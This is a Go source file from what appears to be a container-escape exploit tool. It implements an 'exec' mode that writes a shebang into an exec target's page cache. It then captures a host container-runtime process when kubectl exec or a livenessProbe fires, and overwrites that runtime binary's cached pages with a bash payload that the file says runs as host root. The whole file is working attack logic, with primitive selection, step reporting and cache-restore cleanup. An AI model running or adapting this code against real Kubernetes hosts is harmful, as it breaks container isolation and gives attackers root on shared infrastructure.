// Package execmode implements the exec escape strategy: overwrite an exec
// target with the /proc/self/exe shebang, wait for a host runtime process, and
// overwrite that process's executable page cache with the payload.
package execmode

import (
	"context"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"time"

	"page-cache-container-escape/internal/core"
	"page-cache-container-escape/internal/engine"
	"page-cache-container-escape/internal/injector"
	"page-cache-container-escape/internal/payload"
	"page-cache-container-escape/internal/targets"
	pccev1alpha1 "page-cache-container-escape/pkg/apis/pcce/v1alpha1"
)

type Mode struct{}

func New() *Mode { return &Mode{} }

func (m *Mode) Name() string { return "exec" }

func (m *Mode) Summary() string {
	return "Overwrite an exec target and wait for a runtime trigger"
}

func (m *Mode) Execute(ctx context.Context, req core.EscapeRequest, primitives *core.PrimitiveRegistry) (*pccev1alpha1.EscapeReport, error) {
	autoViaLinker := false
	if !req.ViaLinker {
		reports := targets.InspectLinkerCandidates(injector.MaxBinarySize())
		if _, usable := targets.FindUsableLinker(reports); !usable {
			if _, canCreate := targets.CanCreatePlaceholder(reports); canCreate {
				req.ViaLinker = true
				autoViaLinker = true
			}
		}
	}
	if req.ViaLinker {
		report, err := m.executeViaLinker(ctx, req, primitives)
		if report != nil && autoViaLinker {
			report.Status.Warnings = append([]string{
				"dynamic linker missing or unusable; selected loader-assisted exec route (runtime placeholder)",
			}, report.Status.Warnings...)
		}
		return report, err
	}
	primitiveReq := req.Primitive
	if primitiveReq == "" {
		primitiveReq = "auto"
	}
	target := req.Target
	if target == "" {
		target = "/bin/sh"
	}
	resolved := target
	if r, err := filepath.EvalSymlinks(target); err == nil {
		resolved = r
	}
	targetDisplay := target
	if resolved != target {
		targetDisplay = target + " -> " + resolved
	}

	report := &pccev1alpha1.EscapeReport{
		TypeMeta: pccev1alpha1.NewTypeMeta(pccev1alpha1.KindEscapeReport),
		Spec: pccev1alpha1.EscapeSpec{
			Command:   "escape",
			Mode:      "exec",
			Primitive: primitiveReq,
			Target:    targetDisplay,
			Payload:   req.Command,
			Restore:   payload.RestoreLabel(req.AutoRestore),
			DryRun:    req.DryRun,
		},
	}

	steps := []pccev1alpha1.Step{
		{Index: 1, Total: 3, Title: "Patch exec target"},
		{Index: 2, Total: 3, Title: "Capture runtime process"},
		{Index: 3, Total: 3, Title: "Patch runtime binary"},
	}
	report.Status.Steps = steps

	// Primitive selection/probe.
	sel, selErr := engine.SelectPrimitive(ctx, primitives, primitiveReq)
	report.Spec.Probes = engine.ProbeEntries(sel.Probes)
	if sel.Selected == nil {
		cause := "no page-cache write primitive is available"
		hint := "ensure the tls module is loaded on the host, or use a kernel affected by Copy Fail"
		var ee *core.ExitError
		if errors.As(selErr, &ee) {
			if ee.Message != "" {
				cause = ee.Message
			}
			if ee.Hint != "" {
				hint = ee.Hint
			}
		}
		markSkipped(report.Status.Steps, 1)
		report.Status.State = "failed"
		report.Status.Cause = cause
		report.Status.Hint = hint
		if selErr == nil {
			selErr = &core.ExitError{Code: core.ExitPrimitive, Message: cause, Hint: hint}
		}
		return report, selErr
	}
	report.Spec.PrimitiveSelected = sel.Selected.Name()

	// Validate the target before planning/executing.
	if err := targets.ValidateShebangTarget(resolved, len(payload.SelfShebang)); err != nil {
		cause := "exec target cannot hold the shebang patch"
		hint := "choose a larger --target binary readable by this user"
		report.Status.Steps[0].Status = "failed"
		report.Status.Steps[0].Summary = fmt.Sprintf("cannot patch %s", resolved)
		markSkipped(report.Status.Steps, 2)
		report.Status.State = "failed"
		report.Status.FailedStep = 1
		report.Status.FailedTitle = report.Status.Steps[0].Title
		report.Status.Cause = cause
		report.Status.Hint = hint
		report.Status.Diagnostics = []string{err.Error()}
		return report, &core.ExitError{Code: core.ExitFailure, Message: cause, Hint: hint, Err: err}
	}

	if req.DryRun {
		for i := range report.Status.Steps {
			report.Status.Steps[i].Status = "pending"
		}
		report.Status.State = "not executed"
		return report, nil
	}

	bashPayload := payload.Bash(payload.Command(req.Command, req.AutoRestore))

	// Save the original target prefix so it can be restored after capture.
	originalTarget := make([]byte, len(payload.SelfShebang))
	targetFile, rerr := os.Open(resolved)
	if rerr == nil {
		var n int
		n, rerr = targetFile.ReadAt(originalTarget, 0)
		if rerr == nil && n != len(originalTarget) {
			rerr = fmt.Errorf("short read: got %d bytes, want %d", n, len(originalTarget))
		}
		_ = targetFile.Close()
	}
	if rerr != nil {
		cause := "failed to read exec target original bytes"
		hint := "ensure the exec target is readable by this user"
		report.Status.Steps[0].Status = "failed"
		markSkipped(report.Status.Steps, 1)
		report.Status.State = "failed"
		report.Status.FailedStep = 1
		report.Status.FailedTitle = report.Status.Steps[0].Title
		report.Status.Cause = cause
		report.Status.Hint = hint
		report.Status.Diagnostics = []string{rerr.Error()}
		return report, &core.ExitError{Code: core.ExitFailure, Message: cause, Hint: hint, Err: rerr}
	}

	// Step 1: patch exec target.
	start := time.Now()
	if err := engine.WritePageCache(ctx, sel.Selected, resolved, 0, []byte(payload.SelfShebang)); err != nil {
		cause, hint := engine.ClassifyWriteError(err, "exec target")
		report.Status.Steps[0].Status = "failed"
		report.Status.Steps[0].DurationMs = time.Since(start).Milliseconds()
		markSkipped(report.Status.Steps, 1)
		report.Status.State = "failed"
		report.Status.FailedStep = 1
		report.Status.FailedTitle = report.Status.Steps[0].Title
		report.Status.Cause = cause
		report.Status.Hint = hint
		report.Status.Diagnostics = []string{err.Error()}
		return report, &core.ExitError{Code: core.ExitFailure, Message: cause, Hint: hint, Err: err}
	}
	targetPatched := true
	targetRestored := false
	restoreTarget := func() error {
		rctx, cancel := context.WithTimeout(context.Background(), 30*time.Second)
		defer cancel()
		return engine.WritePageCache(rctx, sel.Selected, resolved, 0, originalTarget)
	}
	defer func() {
		if targetPatched && !targetRestored {
			if err := restoreTarget(); err == nil {
				targetRestored = true
				if report.Status.Steps[0].Details != nil {
					report.Status.Steps[0].Details["restored"] = true
				}
			}
		}
	}()

	report.Status.Steps[0].Status = "succeeded"
	report.Status.Steps[0].Summary = fmt.Sprintf("wrote shebang to %s page cache", resolved)
	report.Status.Steps[0].DurationMs = time.Since(start).Milliseconds()
	report.Status.Steps[0].Details = map[string]any{
		"path":         resolved,
		"bytesWritten": len(payload.SelfShebang),
		"content":      payload.SelfShebang,
		"primitive":    sel.Selected.Name(),
	}

	// Step 2: capture runtime process.
	start = time.Now()
	captured, err := targets.CaptureTarget(ctx, req.Timeout)
	if err != nil {
		cause := "no runtime process appeared within timeout"
		if errors.Is(err, context.Canceled) {
			cause = "capture was canceled"
		} else if !errors.Is(err, context.DeadlineExceeded) && req.Timeout == 0 {
			cause = "failed to scan for runtime process"
		}
		hint := "trigger a kubectl exec into the pod or configure an exec livenessProbe"
		report.Status.Steps[1].Status = "failed"
		report.Status.Steps[1].DurationMs = time.Since(start).Milliseconds()
		report.Status.Steps[2].Status = "skipped"
		report.Status.State = "failed"
		report.Status.FailedStep = 2
		report.Status.FailedTitle = report.Status.Steps[1].Title
		report.Status.Cause = cause
		report.Status.Hint = hint
		report.Status.Diagnostics = []string{err.Error()}
		return report, &core.ExitError{Code: core.ExitFailure, Message: cause, Hint: hint, Err: err}
	}
	if captured.File != nil {
		defer captured.File.Close()
	}
	report.Status.Steps[1].Status = "succeeded"
	report.Status.Steps[1].Summary = fmt.Sprintf("captured runtime pid=%d fd=%d", captured.PID, captured.FD)
	report.Status.Steps[1].DurationMs = time.Since(start).Milliseconds()
	report.Status.Steps[1].Details = map[string]any{
		"pid":     captured.PID,
		"fd":      captured.FD,
		"exePath": captured.ExePath,
	}

	// Restore the exec target before patching the runtime. On older kernels the
	// page-cache write can leave the page dirty; restoring the original bytes
	// prevents writeback from persisting the shebang into the container layer.
	if err := restoreTarget(); err != nil {
		report.Status.Warnings = append(report.Status.Warnings, fmt.Sprintf("failed to restore exec target page cache: %v", err))
		report.Status.Diagnostics = append(report.Status.Diagnostics, "restore exec target: "+err.Error())
	} else {
		targetRestored = true
		report.Status.Steps[0].Details["restored"] = true
	}

	// Step 3: patch runtime page cache.
	start = time.Now()
	runtimePath := fmt.Sprintf("/proc/self/fd/%d", captured.FD)
	if err := engine.WritePageCache(ctx, sel.Selected, runtimePath, 0, bashPayload); err != nil {
		cause, hint := engine.ClassifyWriteError(err, "runtime binary")
		report.Status.Steps[2].Status = "failed"
		report.Status.Steps[2].DurationMs = time.Since(start).Milliseconds()
		report.Status.State = "failed"
		report.Status.FailedStep = 3
		report.Status.FailedTitle = report.Status.Steps[2].Title
		report.Status.Cause = cause
		report.Status.Hint = hint
		report.Status.Diagnostics = []string{err.Error()}
		return report, &core.ExitError{Code: core.ExitFailure, Message: cause, Hint: hint, Err: err}
	}
	report.Status.Steps[2].Status = "succeeded"
	report.Status.Steps[2].Summary = "wrote payload to runtime page cache"
	report.Status.Steps[2].DurationMs = time.Since(start).Milliseconds()
	report.Status.Steps[2].Details = map[string]any{
		"path":         runtimePath,
		"bytesWritten": len(bashPayload),
		"pid":          captured.PID,
		"fd":           captured.FD,
	}

	report.Status.State = "armed"
	report.Status.Next = []string{
		"The payload runs as host root on the next runtime invocation.",
		"Trigger: livenessProbe exec or another kubectl exec into this pod.",
	}
	if req.AutoRestore {
		report.Status.Restore = "automatic via drop_caches after the payload runs."
	} else {
		report.Status.Restore = "manual; run echo 3 > /proc/sys/vm/drop_caches on the host after verification."
	}
	return report, nil
}

func markSkipped(steps []pccev1alpha1.Step, fromIndex int) {
	for i := range steps {
		if steps[i].Index >= fromIndex {
			steps[i].Status = "skipped"
		}
	}
}
